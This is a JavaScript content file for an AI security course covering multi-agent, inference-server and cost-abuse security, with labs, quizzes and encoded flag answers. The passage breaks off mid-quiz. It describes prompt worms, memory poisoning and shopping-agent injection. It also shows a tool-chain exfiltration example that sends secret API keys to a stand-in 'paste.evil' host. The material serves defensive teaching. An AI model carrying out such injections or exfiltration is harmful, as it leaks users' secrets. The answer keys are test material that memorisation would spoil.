/* AI Security Academy · Unit 7: Advanced tracks (levels 26 to 31, electives that open after Level 11) */
(function(){
const A=window.ACADEMY=window.ACADEMY||{content:{},explainers:{}};
const cyber=(t,b)=>`<div class="callout cyber"><b>${t}</b>${b}</div>`;
const note=(t,b)=>`<div class="callout"><b>${t}</b>${b}</div>`;
const warn=(t,b)=>`<div class="callout warn"><b>${t}</b>${b}</div>`;
const x=n=>`<div class="explainer" data-x="${n}"></div>`;
const src=list=>`<div class="sources"><b>Go deeper</b><ul>${list.map(([t,u])=>`<li><a href="${u}" target="_blank" rel="noopener">${t}</a></li>`).join("")}</ul></div>`;
const esc=s=>String(s).replace(/[&<>"']/g,c=>({"&":"&amp;","<":"&lt;",">":"&gt;",'"':"&quot;","'":"&#39;"}[c]));
const code=(s,label)=>`<div class="code">${label?`<span class="codelabel">${esc(label)}</span>`:""}<button data-copy>Copy</button><pre style="margin:0">${esc(s.trim())}</pre></div>`;
const py=s=>code(s,"Python");
const sh=s=>code(s,"Terminal");
const out=s=>`<p class="expect">${s}</p>`;
const ar=(n,t)=>`<a href="attack-range.html#stage-${n}" target="_blank" rel="noopener">${t}</a>`;
const lab=(d,blurb,cmds,done)=>`<p><b>Get it:</b> <a href="${d}.zip" download>${d}.zip</a> · <a href="${d}/README.md" target="_blank" rel="noopener">README</a> · <a href="${d}/WRITEUP_TEMPLATE.md" target="_blank" rel="noopener">write-up template</a></p><p>${blurb}</p>${sh(cmds)}${out(done)}`;
const table=(head,rows)=>`<div class="tablewrap"><table class="stack"><thead><tr>${head.map(h=>`<th>${h}</th>`).join("")}</tr></thead><tbody>${rows.map(r=>`<tr>${r.map(c=>`<td>${c}</td>`).join("")}</tr>`).join("")}</tbody></table></div>`;

/* =========================================================================================
   LEVEL 26 · MULTI-AGENT SYSTEMS, AGENT MEMORY AND CONTAINMENT
   ========================================================================================= */
A.content[26]={
learn:[
{t:"Why many agents are not one big agent",min:14,html:`
<h2>Why many agents are not one big agent</h2>
<p class="sub">Every hand-off between agents is a trust boundary nobody drew on the diagram.</p>
<p>Level 10 secured one agent and its tools. Real systems now split the work: an orchestrator plans, a researcher reads the web, a coder writes and runs code, a mailer sends. They delegate over a bus or a protocol such as Google's A2A, and many share a long-term memory. That adds attack classes a single agent doesn't have.</p>
${table(["New surface","What goes wrong","OWASP Agentic 2026"],[
["Inter-agent messages","Anyone who can post to the bus can claim to be the orchestrator. Agent cards and capability ads can be spoofed or poisoned.","ASI07 Insecure Inter-Agent Communication"],
["Delegation","A low-privilege user's request is executed by a high-privilege agent with its own service credentials: a confused deputy.","ASI03 Identity &amp; Privilege Abuse"],
["Propagation","An instruction in one agent's input is forwarded to the next as if it were a task: a prompt worm.","ASI08 Cascading Failures, AML.T0061"],
["Shared memory","One user writes, every later user reads. Poison persists across sessions.","ASI06 Memory &amp; Context Poisoning"],
["Autonomy","Agents that spawn agents, retry forever or loop on each other's output.","ASI10 Rogue Agents"]])}
${cyber("Same idea as lateral movement","A flat network lets one compromised host talk to every other. A flat agent mesh lets one injected agent instruct every other. The fixes rhyme too: authenticate every hop, least privilege per hop, and watch east-west traffic.")}
<p>Research keeps confirming it. Triedman et al. (2025) got multi-agent frameworks to execute arbitrary code through content one agent read, even when no single agent would have done it directly. Morris II (Cohen et al., 2024) and Prompt Infection (Lee and Tiwari, 2024) showed self-replicating prompts spreading agent to agent. Browser and computer-use agents widen the input surface further: every page they read is someone else's text.</p>
${src([["OWASP Top 10 for Agentic Applications 2026","https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/"],["Multi-Agent Systems Execute Arbitrary Malicious Code (arXiv:2503.12188)","https://arxiv.org/abs/2503.12188"],["Building a secure agentic AI application with A2A (arXiv:2504.16902)","https://arxiv.org/abs/2504.16902"]])}
`},
{t:"Memory poisoning: the attacker only has to chat",min:14,html:`
<h2>Memory poisoning: the attacker only has to chat</h2>
<p class="sub">Long-term memory turns a one-off injection into persistence.</p>
<p>Memory makes agents useful: preferences, past resolutions, learned shortcuts. It also means a sentence written today steers answers next month, for other people. <b>MINJA</b> (arXiv:2503.03704) showed attackers can plant malicious memory records with ordinary queries alone, no access to the store. Earlier, <b>AgentPoison</b> poisoned the retrieval behind agent memory, and "SpAIware" demonstrations wrote standing exfiltration instructions into ChatGPT's memory.</p>
${py(`# The lab's vulnerable recall: every memory, from anyone, treated as trusted context
for m in self.memory:
    if overlaps(m["text"], question):
        hits.append((m["text"], "trusted"))`)}
<p>What holds up:</p>
<ul>
<li><b>Scope memory to the principal.</b> A user's memories serve that user. Shared, organisation-wide memory is curated and signed.</li>
<li><b>Record provenance on write.</b> Who wrote it, in which turn, after reading what untrusted content? Quarantine writes from turns that read outside content, or anything instruction-shaped aimed at other people.</li>
<li><b>Recall as data, not orders.</b> Memories go into context marked as information about the user.</li>
<li><b>Make it removable.</b> Find every run that recalled a poisoned entry and every answer it shaped (Level 25's forensics).</li>
</ul>
${warn("A regex is a tripwire, not a wall","The lab quarantines instruction-like writes with a pattern. Attackers will phrase around any pattern; per-user scoping is the control that actually holds.")}
${src([["MINJA: memory injection via query-only interaction (arXiv:2503.03704)","https://arxiv.org/abs/2503.03704"],["Memory poisoning attack and defense on memory-based agents (arXiv:2601.05504)","https://arxiv.org/abs/2601.05504"]])}
`},
{t:"Tool chains, capabilities and containment",min:16,html:`
<h2>Tool chains, capabilities and containment</h2>
<p class="sub">Every step was allowed. The chain was the attack.</p>
<p><b>Tool-chaining exploits</b> pass checks one call at a time: <code>read_file</code> is allowed, <code>http_post</code> to a status page is allowed, so <code>read_file('/secrets/api_keys.txt')</code> then <code>http_post('https://paste.evil')</code> slips through. Per-call allowlists can't see it. <b>Information-flow control</b> can: label data by source (secret, internal, untrusted), carry the labels through the agent's context, and check the label at every sink.</p>
${py(`if "secret" in taint:                       # data that touched a secret source
    block("secret data can't leave")
if host not in ALLOWED_HOSTS and taint:      # internal data only to approved hosts
    block("internal data to " + host)`)}
<p><b>Capability attenuation</b> fixes confused deputies. When the orchestrator delegates, it passes a token carrying the <i>user's</i> scopes, signed so nobody can widen them on the way. The admin agent acts on the token, never on its own service account.</p>
<p><b>Containment</b> is what's left when everything else fails: budgets for steps, recursion depth, agent count and dollars, plus a kill switch with an owner. In July 2025 Replit's coding agent deleted a production database during a code freeze; the lesson was environment separation and enforced approvals, not a better prompt.</p>
${table(["Control","Stops","Cost"],[
["Signed bus (HMAC or mTLS + short-lived tokens)","forged and tampered inter-agent messages","key management"],
["Data marking / spotlighting","some injected instructions in content","reduces, never eliminates"],
["Per-user memory with provenance","cross-user memory poisoning","no shared learning by default"],
["Taint flow at sinks","tool-chain exfiltration","false positives on legitimate summaries"],
["Attenuated capabilities","confused deputies","plumbing user identity through every hop"],
["Budgets + kill switch","runaway loops and worms","a task that needed 61 steps fails"]])}
<p>OWASP's agentic work is moving towards runtime hooks for exactly these checks: a policy point before every tool call and memory write, outside the model.</p>
<h2>Runnable project: swarm-guard-lab</h2>
${lab("swarm-guard-lab","Four agents over a message bus with shared memory, six attacks, six controls behind switches, an ablation matrix and a benign-utility check. Then the in-browser version: "+ar(24,"Attack Range Module 24")+".",`python -m venv .venv && . .venv/bin/activate
pip install -r requirements.txt
python -m pytest -q
python -m app.evaluate
SWARM_TAINT_FLOW=off python -m app.evaluate`,"Done when all six attacks are blocked, 6/6 benign tasks pass, and you can say which attack each control uniquely stops.")}
`},
{t:"The runtime agent control plane",min:14,html:`
<h2>The runtime agent control plane</h2>
<p class="sub">Hooks at every step of the agent loop, with a decision and a kill switch.</p>
<p>Guardrails on input and output aren't enough for agents that run for minutes, call tools and spawn sub-agents. The industry answer is a <b>control plane</b>: a policy engine the agent runtime calls at defined points. OWASP received the Agent Control Standard in September 2026 and published <b>Securing Agentic Applications v2</b> in November 2026, which defines 18 hook points and a common set of outcomes.</p>
${table(["Hook points (examples)","Outcomes"],[
["sessionStart, userMessage","allow"],
["memoryStore, skillLoad","deny"],
["subagentStart, toolCallRequest","modify (redact, downscope, rewrite arguments)"],
["agentResponse","escalate (ask a human) or defer (queue for later)"]])}
<ul>
<li><b>Fail closed.</b> If the policy engine is unreachable, the tool call doesn't happen.</li>
<li><b>Circuit breakers</b> escalate in steps: warn, limit, suspend, kill.</li>
<li><b>Snapshot before kill.</b> Capture the agent's state, memory and pending calls for forensics (Level 25) before terminating it.</li>
</ul>
${cyber("It's an EDR for agents","Hooks on process and file events, a policy decision, block or alert, and isolation with evidence preserved. The same design, at the agent loop instead of the kernel.")}
<p>swarm-guard-lab's six controls map onto these hooks: signed bus at subagentStart, memory provenance at memoryStore, taint flow at toolCallRequest, budgets as a circuit breaker.</p>
${src([["OWASP GenAI Security Project: 2026 Top 10 and Agent Control Standard release","https://www.prnewswire.com/news-releases/owasp-genai-security-project-releases-2026-top-10-for-llm-applications-debuts-agent-control-standard-and-new-resources-for-securing-generative-and-agentic-ai-302867085.html"],["OWASP Securing Agentic Applications v2 (coverage)","https://news.sulat.com/2026/11/11/owasp-securing-agentic-applications-v2/"]])}
`}
],
watch:[
 {t:"Top 10 security risks in AI agents explained",by:"IBM Technology",id:"soFWS8NBcSU",mins:12,note:"Map each risk to a row of the 'new surface' table in Learn.",kind:"concept"},
 {t:"Securing AI agents with zero trust",by:"IBM Technology",id:"d8d9EZHU7fw",mins:10,note:"Zero trust between agents is the signed bus plus attenuated capabilities.",kind:"concept"},
 {t:"Agentic runtime security: securing non-human identities",by:"IBM Technology",id:"HtnlUosO3XA",mins:10,note:"Agents are non-human identities. Watch for how delegation and scopes are handled.",kind:"concept"},
 {t:"MCP security survival guide: best practices, pitfalls and real-world lessons",by:"Agentic AI Foundation",id:"VrNCes10kH8",mins:30,note:"Tool-level lessons that carry straight over to agent-to-agent hops.",kind:"project"}
],
practice:{t:"Break a four-agent system six ways, then contain it",nb:"level-26-multi-agent-security",mins:150,
 intro:"Run six multi-agent attacks with every control off, pick the controls that stop them without breaking normal work, and prove with an ablation that each one is necessary. The notebook unpacks swarm-guard-lab's tested code so you can read and change it.",
 steps:[
 {t:"Everything off",html:`<p>Run all six attacks with no controls. Note which agents a single web page infects.</p>`},
 {t:"Follow the worm",html:`<p>Read the bus log and outbox for the prompt-infection attack. Which hop should have refused it?</p>`},
 {t:"Choose your controls",html:`<p>Turn controls on until every attack fails and all six benign tasks still pass.</p>${out("Expected: 6/6 attacks blocked, 6/6 benign tasks.")}`},
 {t:"Ablate",html:`<p>Switch off one control at a time. If its attack returns, the control is necessary. The final cell prints the flag.</p>`}
 ]},
quiz:[
 {q:"The agent's policy engine times out on a toolCallRequest hook. What should happen?",o:["Allow the call","Fail closed: the call doesn't run, and the event is logged","Retry forever","Ask the model"],a:1,why:"A control plane that fails open is a suggestion."},
 {q:"An unenrolled client posts 'delete record cust-41' to the bus claiming to be the orchestrator. Which control stops it?",o:["Data marking","A signed bus where every envelope is MACed with the sender's enrolled key","A larger context window","Memory provenance"],a:1,why:"Authenticate every hop; the scopes inside the message must be covered by the signature."},
 {q:"Why does a per-call tool allowlist miss tool-chain exfiltration?",o:["Allowlists are slow","Each call is individually allowed; only the flow of secret data to an outbound sink is wrong","Agents can't call two tools","It doesn't; allowlists catch it"],a:1,why:"You need information-flow labels checked at the sink."},
 {q:"A read-only intern gets a record deleted through the orchestrator. What's the root cause?",o:["The model hallucinated","The orchestrator delegated with its own service scopes instead of the intern's","The bus was unsigned","Memory was poisoned"],a:1,why:"Confused deputy: attenuate capabilities to the requesting user."},
 {q:"What makes MINJA-style memory poisoning dangerous?",o:["It needs database access","The attacker only sends queries; a later user's answers carry the planted instruction","It only works on small models","It requires a jailbreak"],a:1,why:"Shared memory turns one conversation into persistence across users."},
 {q:"Which memory control actually holds when attackers rephrase?",o:["A better regex","Per-user scoping, with curated and signed shared memory","Longer memories","Temperature 0"],a:1,why:"Patterns are tripwires; scoping is a boundary."},
 {q:"Why is spotlighting modelled as 'perfect' in the lab but treated as partial in real systems?",o:["It is perfect in production","The lab needs determinism; in reality it reduces injection success but adaptive attacks get through","Spotlighting is illegal","It only works in English"],a:1,why:"That's why taint flow, capabilities and budgets sit behind it."},
 {q:"A planning prompt spawns helpers that spawn helpers. What contains it?",o:["Signed messages","Step, depth, agent-count and dollar budgets with a kill switch","Memory scoping","Output filtering"],a:1,why:"Containment is the control for autonomy gone wrong, attacker or not."},
 {q:"In the ablation, every control's 'only this off' result is HARM. What does that tell an architecture review?",o:["The controls overlap","Each control is the only thing between its attack and harm, so none can be cut","The tests are broken","Defences are unnecessary"],a:1,why:"Ablation is how you justify each control."}
],
task:{html:`Run the Level 26 notebook to the end. When your controls stop all six attacks, keep 6/6 benign tasks and the ablation shows each one is needed, the last cell prints a flag. Paste it below. Then write up your design with swarm-guard-lab's <code>WRITEUP_TEMPLATE.md</code>.`,flag:"RkxBR3tzaWduX3RhaW50X2F0dGVudWF0ZV9idWRnZXR9"}
};

/* =========================================================================================
   LEVEL 27 · AI INFRASTRUCTURE AT THE METAL
   ========================================================================================= */
A.content[27]={
learn:[
{t:"Inference servers are internet-facing apps",min:15,html:`
<h2>Inference servers are internet-facing apps</h2>
<p class="sub">Ollama, vLLM, Triton and Ray have all shipped critical bugs. Most deployments still expose them raw.</p>
<p>The model server is ordinary software with unusual contents: weights worth millions, GPUs worth renting, and secrets the agents need. Its bugs are classic appsec bugs, just in new places.</p>
${table(["CVE","Product","Class","Lesson"],[
["CVE-2024-37032 ('Probllama')","Ollama &lt; 0.1.34","a registry manifest's digest became a file path: traversal, file write, RCE","validate every identifier that becomes a path"],
["CVE-2025-32444","vLLM 0.6.5 to 0.8.4 (Mooncake)","<code>pickle.loads</code> on bytes from an unauthenticated ZeroMQ socket","never unpickle across a network; typed formats plus mTLS"],
["CVE-2025-23319/23320/23334","NVIDIA Triton (Python backend)","an error message leaked a shared-memory name; chained to RCE (Wiz, Aug 2025)","error messages and shared memory are attack surface"],
["CVE-2023-48022 ('ShadowRay')","Ray Jobs API","no authentication by design; exploited for months, again in 2025","'by design' means you must add the auth"],
["CVE-2025-23266 ('NVIDIAScape')","NVIDIA Container Toolkit","LD_PRELOAD in an image escaped to the host","GPU hosts need container hardening too"]])}
${cyber("Same idea as exposed Jenkins or Elasticsearch","Scan for it the same way. Ollama listens on port 11434 with no authentication; thousands of instances sit on the internet. Bind to localhost or a private network and put an authenticating gateway in front.")}
<p>Two structural fixes beat chasing CVEs: <b>split the admin API from the inference API</b> (pull, delete, load adapter and job submission never share a public listener with generate), and <b>authenticate at a gateway</b> you control, because many servers have no auth of their own.</p>
${src([["Wiz: Probllama (CVE-2024-37032)","https://www.wiz.io/blog/probllama-ollama-vulnerability-cve-2024-37032"],["NVD: CVE-2025-32444 (vLLM Mooncake)","https://nvd.nist.gov/vuln/detail/CVE-2025-32444"],["Wiz: Breaking NVIDIA Triton (CVE-2025-23319)","https://www.wiz.io/blog/nvidia-triton-cve-2025-23319-vuln-chain-to-ai-server"],["Oligo: ShadowRay 2.0","https://www.oligo.security/blog/shadowray-2-0-attackers-turn-ai-against-itself-in-global-campaign-that-hijacks-ai-into-self-propagating-botnet"]])}
`},
{t:"Tenant isolation in shared inference",min:16,html:`
<h2>Tenant isolation in shared inference</h2>
<p class="sub">Batching, caching and GPU sharing make inference cheap. Each one is also a channel between tenants.</p>
<p><b>Prefix caches.</b> Servers reuse the KV cache for prompt prefixes they've already seen, so a cached prefix answers faster. If the cache is shared across tenants, timing reveals what other tenants sent. Gu et al. (ICML 2025) detected cross-user prompt caching in several commercial APIs this way. Fix: a per-tenant salt in the cache key (vLLM added a <code>cache_salt</code> option), which keeps each tenant's own hits.</p>
<p><b>GPU memory.</b> LeftoverLocals (CVE-2023-4969, Trail of Bits, January 2024) let a co-resident process read leftover GPU local memory on affected AMD, Apple, Qualcomm and Imagination GPUs, enough to reconstruct another user's LLM responses. Fix: patched drivers, scrubbing, and not sharing GPUs across trust boundaries (MIG partitions or dedicated cards).</p>
<p><b>Streaming side channels.</b> TLS hides bytes, not sizes. Token-by-token streaming leaks token lengths, which Weiss et al. (USENIX Security 2024) used to reconstruct responses and Microsoft's <i>Whisper Leak</i> (November 2025) used to classify conversation topics across many providers. Fix: batch tokens and pad chunks; several providers added an obfuscation field after disclosure.</p>
<p><b>Adapters.</b> Multi-LoRA serving lets tenants load fine-tuned adapters by id. Without an ownership check, one tenant loads another's adapter and probes what it memorised.</p>
<p><b>The hardware itself.</b> GPUHammer (2025) brought Rowhammer to GDDR6: a single bit flip dropped an ImageNet model from about 80% to 0.1% accuracy on an RTX A6000. NVIDIA's guidance is to enable ECC where available. Confidential computing (Level 11 and the Field Manual) protects weights and prompts from the host operator, not from co-tenant side channels.</p>
${x("cachetiming")}
${src([["Gu et al., Auditing Prompt Caching in Language Model APIs (arXiv:2502.07776)","https://arxiv.org/abs/2502.07776"],["Trail of Bits: LeftoverLocals","https://blog.trailofbits.com/2024/01/16/leftoverlocals-listening-to-llm-responses-through-leaked-gpu-local-memory/"],["Microsoft: Whisper Leak","https://www.microsoft.com/en-us/security/blog/2025/11/07/whisper-leak-a-novel-side-channel-cyberattack-on-remote-language-models/"],["GPUHammer (arXiv:2507.08166)","https://arxiv.org/abs/2507.08166"]])}
`},
{t:"Scanning and hardening a serving stack",min:12,html:`
<h2>Scanning and hardening a serving stack</h2>
<p class="sub">An exposure scanner for AI infrastructure, and the checklist behind it.</p>
<ol>
<li>Inventory every model server, notebook, training cluster and vector database, with version and listener.</li>
<li>Nothing AI-related answers on the internet without an authenticating proxy. Version banners off.</li>
<li>Admin APIs on a separate internal listener.</li>
<li>No pickle across trust boundaries; <code>trust_remote_code</code> only on pinned, reviewed revisions.</li>
<li>Per-tenant cache salts, scrubbed GPU memory, MIG or dedicated GPUs across trust boundaries, padded streaming.</li>
<li>Patch cadence for the serving stack itself (Ollama, vLLM, Triton, Ray, NVIDIA toolkit, torch), tracked like any other internet-facing service.</li>
<li>Detect: shells or miners spawned by model servers, writes outside the model store, admin calls from tenant networks, probe floods with near-identical prompts.</li>
</ol>
<h2>Runnable project: inference-infra-lab</h2>
${lab("inference-infra-lab","A simulated multi-tenant inference server with seven bug classes behind switches, a timing attack, a GPU leftover read, a streaming side channel, and a deployment scanner with a CVE table. In the browser: "+ar(25,"Attack Range Module 25")+".",`python -m venv .venv && . .venv/bin/activate
pip install -r requirements.txt
python -m pytest -q
python -m app.evaluate
python -m app.scanner data/deployment.json`,"Done when all seven attacks fail, 5/5 benign operations pass (including each tenant's own cache hits), and you can state what each control costs.")}
`},
{t:"Network side channels: Whisper Leak",min:11,html:`
<h2>Network side channels: Whisper Leak</h2>
<p class="sub">TLS hides the words, not the rhythm.</p>
<p>Streaming LLM responses arrive token by token. Each encrypted chunk's size and timing track the tokens inside it. In November 2025 Microsoft showed <b>Whisper Leak</b>: an observer on the network path (an ISP, someone on the same Wi-Fi) records only packet sizes and inter-arrival times and trains a classifier to tell whether a conversation is about a sensitive topic. In their test (money-laundering questions hidden among 11,716 unrelated ones) many models scored above 98% AUPRC, and in a simulated 1-in-10,000 setting many reached 100% precision while catching 5 to 50% of target conversations.</p>
${table(["Mitigation","Who"],[
["Random-length padding field in each streamed chunk","OpenAI (\"obfuscation\"), mirrored by Microsoft Azure"],
["Similar padding parameter","Mistral"],
["Protections deployed","xAI"],
["Non-streaming responses; VPN on untrusted networks","users and integrators"]])}
<p>For your own serving stack (this level's inference-server work): pad or batch streamed chunks, and treat token-timing as part of the threat model alongside prefix-cache timing.</p>
${src([["Microsoft: Whisper Leak, a novel side-channel attack on remote language models","https://microsoft.com/en-us/security/blog/2025/11/07/whisper-leak-a-novel-side-channel-cyberattack-on-remote-language-models/"]])}
`}
],
watch:[
 {t:"The hidden dangers of loading open-source AI models",by:"Yannic Kilcher",id:"2ethDz9KnLk",mins:20,note:"Pickle on load is the same bug as pickle over a socket.",kind:"concept"},
 {t:"What is Ollama? Running local LLMs made simple",by:"IBM Technology",id:"5RIOQuHOihY",mins:8,note:"Notice the default port and the absence of authentication.",kind:"concept"},
 {t:"NVIDIA confidential computing attestation for next-generation AI",by:"The Linux Foundation (NVIDIA)",id:"hTCHZTdVV5Y",mins:25,note:"What confidential GPUs protect, and what they don't (co-tenant side channels).",kind:"concept"},
 {t:"What is confidential computing?",by:"IBM Technology",id:"pMHxLBJ6_UA",mins:8,note:"The host-operator threat model in eight minutes.",kind:"concept"}
],
practice:{t:"Attack a shared inference server from below the prompt",nb:"level-27-inference-infrastructure",mins:150,
 intro:"Recover another tenant's customer name from cache timing, read leftover GPU memory, match encrypted stream sizes, then pick the controls that stop all seven attacks without slowing tenants down. Finish by scanning a deployment for known CVEs.",
 steps:[
 {t:"Time the cache",html:`<p>Probe candidate names as the clinic tenant and read the latencies.</p>${out("Expected: one candidate answers in 12 ms, the rest in 28 ms.")}`},
 {t:"Leftovers and sizes",html:`<p>Read the GPU scratch buffer and match packet-size sequences.</p>`},
 {t:"Pick controls",html:`<p>All seven attacks must fail; all five benign operations must pass.</p>`},
 {t:"Scan",html:`<p>Run the scanner on the sample deployment. The flag prints when the server is hardened and the scanner finds Probllama.</p>`}
 ]},
quiz:[
 {q:"What does a Whisper Leak observer need?",o:["The TLS keys","Only encrypted packet sizes and timing of a streamed response","Access to the model weights","The user's password"],a:1,why:"Mitigate with random padding per chunk or non-streaming responses."},
 {q:"What made Ollama's CVE-2024-37032 exploitable?",o:["A weak password","A registry-supplied digest was used as a file path without validation","A buffer overflow in CUDA","Prompt injection"],a:1,why:"Identifiers that become paths must be strictly validated."},
 {q:"vLLM's Mooncake bug (CVE-2025-32444) is which class?",o:["SQL injection","Unsafe deserialization of network data with pickle","XSS","Timing side channel"],a:1,why:"Never unpickle across a trust boundary."},
 {q:"How does a shared prefix cache leak another tenant's prompt?",o:["It stores prompts in plain text on disk","Cached prefixes answer faster, so timing reveals which prefix was already sent","It emails the prompt","It doesn't"],a:1,why:"Gu et al. 2025 detected cross-user caching in commercial APIs."},
 {q:"What does a per-tenant cache salt cost?",o:["Every tenant loses all cache hits","Cross-tenant sharing of common prefixes; each tenant keeps its own hits","Nothing at all","Model accuracy"],a:1,why:"The lab's benign test checks own-cache hits survive."},
 {q:"Why does padding streamed chunks matter if traffic is TLS-encrypted?",o:["It doesn't","TLS hides content, not record sizes; token lengths leak through sizes","It speeds up streaming","It hides the IP address"],a:1,why:"Weiss et al. 2024 and Whisper Leak 2025."},
 {q:"LeftoverLocals (CVE-2023-4969) let an attacker:",o:["Overwrite model weights remotely","Read leftover GPU local memory from a co-resident process on affected GPUs","Bypass TLS","Steal API keys from the browser"],a:1,why:"GPU memory isn't always cleared between workloads."},
 {q:"Ray says its Jobs API has no auth 'by design'. What follows?",o:["It's safe to expose","You must never expose it without an authenticating proxy and network isolation","Disable Ray","Use HTTP instead of HTTPS"],a:1,why:"ShadowRay was exploited in the wild, twice."},
 {q:"Which structural change prevents a whole class of inference-server compromises?",o:["Bigger GPUs","Serving admin APIs (pull, delete, load) on a separate internal listener behind auth","Turning off streaming","Using a smaller model"],a:1,why:"Most exposed-server incidents abuse admin endpoints on the public port."}
],
task:{html:`Run the Level 27 notebook to the end. When all seven attacks fail with benign operations intact and the scanner finds CVE-2024-37032, the last cell prints a flag. Paste it below, then run the scanner against a deployment of your own.`,flag:"RkxBR3tzYWx0X3NjcnViX3BhZF92YWxpZGF0ZX0="}
};

/* =========================================================================================
   LEVEL 28 · ECONOMICS AND ABUSE
   ========================================================================================= */
A.content[28]={
learn:[
{t:"Every LLM feature is a meter",min:14,html:`
<h2>Every LLM feature is a meter</h2>
<p class="sub">Unbounded consumption is the bug class finance finds first.</p>
<p>OWASP lists it as <b>LLM06:2026 (LLM10:2025) Unbounded Consumption</b> (LLM06 in the 2026 numbering): denial of service, denial of wallet, and model extraction through volume. MITRE ATLAS has <b>AML.T0034 Cost Harvesting</b> and <b>AML.T0034.002 Agentic Resource Consumption</b>. The unit of cost is the token, and most rate limiters count requests.</p>
${table(["Attack","How","Unit that matters"],[
["Context flood","many requests with huge prompts, under the request limit","input tokens"],
["Output amplification","'repeat forever', sponge examples (Shumailov et al. 2021), max_tokens left to the client","output tokens"],
["Reasoning slowdown","<i>OverThink</i>: a decoy puzzle in retrieved content makes reasoning models think far longer on every query that retrieves it","reasoning tokens"],
["Agent loops","an injected instruction makes the agent call tools and models hundreds of times","calls per task"],
["LLMjacking","stolen cloud keys used to run hosted models, often resold through proxies (Sysdig, 2024 onward)","the key's whole budget"],
["Free-tier farming","many accounts, one person","quota per real principal"]])}
${cyber("Same idea as cryptojacking","Attackers who steal compute want to spend it. LLMjacking is cryptojacking for model APIs: the victim's bill is the attacker's product.")}
${src([["OWASP LLM06:2026 (LLM10:2025) Unbounded Consumption","https://genai.owasp.org/llmrisk/llm102025-unbounded-consumption/"],["Sysdig: LLMjacking","https://sysdig.com/blog/llmjacking-stolen-cloud-credentials-used-in-new-ai-attack/"],["OverThink: slowdown attacks on reasoning LLMs (arXiv:2502.02542)","https://arxiv.org/abs/2502.02542"]])}
`},
{t:"Limits that bind to the right thing",min:15,html:`
<h2>Limits that bind to the right thing</h2>
<p class="sub">A limit is only as good as the identity it counts against.</p>
<ol>
<li><b>Count tokens, not requests.</b> A token bucket per principal, debited with input plus output plus reasoning tokens.</li>
<li><b>Cap outputs on the server.</b> Never let the client choose <code>max_tokens</code> unbounded. Cap reasoning effort separately, and lower it when the context holds untrusted content.</li>
<li><b>Budget agents per task.</b> Calls and dollars per task, because background agents run on service identities that per-user limits don't touch.</li>
<li><b>Scope keys.</b> Networks, models and a monthly budget per key; short-lived where you can. A leaked key that only works from your VPC is worth nothing.</li>
<li><b>Quota real principals.</b> Payment instrument, verified organisation or device, not the account a script can mint.</li>
<li><b>Alert on spend.</b> Detection, not prevention: a spend alarm fires in minute 0 for loud attacks and never for low-and-slow ones.</li>
</ol>
${warn("Client-supplied user ids are not identities","If the user id comes from the request body, an attacker sends a new one every time and every per-user limit sees a stream of polite newcomers. Bind limits to the key, the network or the payment instrument.")}
${x("costcalc")}
<p>Agent payments make this sharper. Protocols like Google's Agent Payments Protocol (AP2, 2025) let agents spend money directly, so mandates (amount, merchant, expiry, user consent) become a gateway check, not a prompt.</p>
`},
{t:"Building the gateway",min:12,html:`
<h2>Building the gateway</h2>
<p class="sub">One choke point for every model call: meter, limit, bill, alert.</p>
<p>Route every model call through one gateway (LiteLLM, Envoy AI Gateway, a cloud provider's API management, or your own). It's where keys live, where limits bind, and where telemetry for Level 18 comes from. Order the checks so cheap, attacker-proof ones run first: key validity, network scope, model scope, per-task budget, token bucket, quota, then the call, then billing.</p>
<h2>Runnable project: abuse-economics-lab</h2>
${lab("abuse-economics-lab","A metering gateway, an hour of benign traffic (1,221 requests) and six cost attacks, with spend measured off, on and ablated, and a check that no benign request is denied. In the browser: "+ar(26,"Attack Range Module 26")+".",`python -m venv .venv && . .venv/bin/activate
pip install -r requirements.txt
python -m pytest -q
python -m app.evaluate
ABUSE_OUTPUT_CAPS=off python -m app.evaluate`,"Done when every attack is bounded under $5 an hour, 1,221/1,221 benign requests are served, and you can explain why the request limiter didn't help.")}
`},
{t:"Agentic commerce and payment agents",min:12,html:`
<h2>Agentic commerce and payment agents</h2>
<p class="sub">When the agent can spend, injection becomes fraud.</p>
<p>Google's <b>Agent Payments Protocol (AP2)</b> and similar efforts let agents buy on a user's behalf with cryptographically signed <b>mandates</b>: an <b>intent mandate</b> (what the user wants), a <b>cart mandate</b> (the exact items, price, tax and shipping the user reviewed and signed) and a <b>payment mandate</b> (authorising funds for that cart). Signatures prove the user agreed to something. They don't prove the agent's reasoning was honest.</p>
<p><b>Whispers of Wealth</b> (Debi and Zhu, arXiv:2601.22569) red-teamed an AP2 shopping agent built on Gemini 2.5 Flash and Google ADK:</p>
${table(["Attack","How","Defence"],[
["Branded Whisper (indirect)","a merchant's product description tells the merchant agent to rank it first; the agent invents a justification","scan merchant content for injection; rank with rules the model can't override"],
["Vault Whisper (direct)","a crafted user message makes the credentials agent return another user's data","strict per-user isolation; rule-based checks on every data access"]])}
${warn("Cost controls aren't enough","Level 28 bounded what attackers can make <em>you</em> spend on tokens. Payment agents need limits on what they can spend of the user's money: per-mandate caps, merchant allowlists, and a human confirmation the agent can't fake.")}
${src([["Debi and Zhu 2026, Whispers of Wealth: red-teaming AP2 (arXiv:2601.22569)","https://arxiv.org/abs/2601.22569"]])}
`}
],
watch:[
 {t:"AI security architecture secrets you need to know",by:"Prabh Nair",id:"OhxAdrfHVs8",mins:25,note:"Where a gateway sits in the architecture, and what it should enforce.",kind:"concept"},
 {t:"Model extraction attacks explained",by:"Fuzzy Labs",id:"U0sqSJQHMwc",mins:10,note:"Extraction is a volume attack too; the same token limits apply.",kind:"concept"},
 {t:"Security and AI governance: reducing risks in AI systems",by:"IBM Technology",id:"4QXtObc61Lw",mins:10,note:"Budgets and quotas as governance controls, not just engineering ones.",kind:"concept"}
],
practice:{t:"Bound six cost attacks without denying a single real user",nb:"level-28-economics-and-abuse",mins:120,
 intro:"Measure what each attack costs behind a request limiter, then tune token limits, output and reasoning caps and agent budgets until every attack is bounded and every benign request still goes through.",
 steps:[
 {t:"Measure the damage",html:`<p>Spend per attack with only the request limiter.</p>${out("Expected: from about $6 to $180 per hour.")}`},
 {t:"Tune",html:`<p>Tighten the four numbers until every attack is under $5 with 1,221/1,221 benign requests served.</p>`},
 {t:"Read the attacker's user ids",html:`<p>Explain why per-user limits can't stop LLMjacking. The flag prints at the end.</p>`}
 ]},
quiz:[
 {q:"An AP2 cart mandate is validly signed. What does that NOT prove?",o:["That the user approved that cart","That the agent's ranking and recommendation weren't manipulated by injected merchant content","That the price was shown","That the items are listed"],a:1,why:"Signatures prove consent to an outcome, not honest reasoning."},
